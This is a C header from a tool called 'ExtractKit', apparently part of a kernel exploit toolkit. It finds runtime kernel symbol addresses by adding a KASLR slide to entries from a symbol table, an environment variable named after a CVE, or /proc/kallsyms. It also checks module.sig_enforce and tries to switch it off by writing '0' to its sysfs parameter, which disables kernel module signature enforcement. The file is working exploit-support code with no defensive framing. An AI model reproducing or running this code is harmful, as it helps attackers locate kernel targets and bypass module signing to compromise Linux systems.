/* SPDX-License-Identifier: MIT
 * ExtractKit: read-only symbol lookup from the full symbol table or live kallsyms.
 * No chain profile or compiled address table is consulted. */
#ifndef EXTRACTKIT_KSYMS_LOOKUP_H
#define EXTRACTKIT_KSYMS_LOOKUP_H

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <ctype.h>
#include <unistd.h>
#include <fcntl.h>

/* NAME 0xADDR (full table) or ADDR type NAME (/proc/kallsyms).
 * A zero address is rejected: kptr_restrict reports it as unreadable, not absent. */
static int ek_lookup_one_file(const char *path, const char *want, unsigned long long *out)
{
    FILE *f = path && path[0] ? fopen(path, "r") : NULL;
    if (!f) return -1;
    char line[512];
    int found = 0;
    unsigned long long a = 0;
    while (fgets(line, sizeof(line), f)) {
        char n1[256], n2[256], n3[256];
        a = 0;
        int k = sscanf(line, "%255s %255s %255s", n1, n2, n3);
        if (k == 2 && !strcmp(n1, want)) {
            char *e = NULL;
            a = strtoull(n2, &e, 0);
            if (e != n2 && *e == 0) found = 1;
        } else if (k == 3 && !strcmp(n3, want)) {
            char *e = NULL;
            a = strtoull(n1, &e, 16);
            if (e != n1 && *e == 0) found = 1;
        }
        if (found) break;
    }
    fclose(f);
    if (!found) return -1;
    if (!a) return 0; /* unreadable address */
    *out = a;
    return 1;
}

/* Resolve the RUNTIME target of want.  A full-table entry is a link-time
 * address and gets slide exactly once; /proc/kallsyms is already relocated
 * and gets no slide.  Source order: EXTRACTKIT_SYMS, CVE99491_SYMS, then
 * /proc/kallsyms.  Returns 1 with a target, 0 when only zero (kptr-hidden)
 * addresses were seen, and -1 when no source contained the symbol. */
static int ek_runtime_target(const char *want, unsigned long long slide,
                             unsigned long long *out)
{
    int saw_zero = 0;
    const char *sources[3];
    unsigned i;
    sources[0] = getenv("EXTRACTKIT_SYMS");
    sources[1] = getenv("CVE99491_SYMS");
    sources[2] = "/proc/kallsyms";
    for (i = 0; i < 3; i++) {
        const char *path = sources[i];
        unsigned long long addr = 0;
        int r;
        if (!path || !path[0])
            continue;
        r = ek_lookup_one_file(path, want, &addr);
        if (r == 1) {
            *out = i < 2 ? addr + slide : addr;
            return 1;
        }
        if (r == 0)
            saw_zero = 1;
    }
    return saw_zero ? 0 : -1;
}

/* State of module.sig_enforce exposed by module_param(bool, 0444 under FORCE).
 * Returns 0 when read, -1 if the parameter is absent/unreadable. */
static int ek_sig_enforce_state(int *state)
{
    static const char *param = "/sys/module/module/parameters/sig_enforce";
    int fd = open(param, O_RDONLY | O_CLOEXEC);
    if (fd < 0) return -1;
    char b[32] = {0};
    ssize_t n = read(fd, b, sizeof(b) - 1);
    close(fd);
    if (n <= 0) return -1;
    char *e = NULL;
    if (b[0] == 'N' || b[0] == 'n') { *state = 0; return 0; }
    long v = strtol(b, &e, 10);
    if (e == b) return -1;
    *state = v != 0;
    return 0;
}

/* Try the normal writable parameter first.  Returns 0 only after readback=0. */
static int ek_sig_enforce_sysfs_try(void)
{
    static const char *param = "/sys/module/module/parameters/sig_enforce";
    int fd = open(param, O_WRONLY | O_CLOEXEC);
    if (fd < 0) return -1;
    ssize_t n = write(fd, "0\n", 2);
    close(fd);
    if (n != 2) return -1;
    int st = -1;
    if (ek_sig_enforce_state(&st) == 0 && st == 0) return 0;
    return -1;
}

#endif
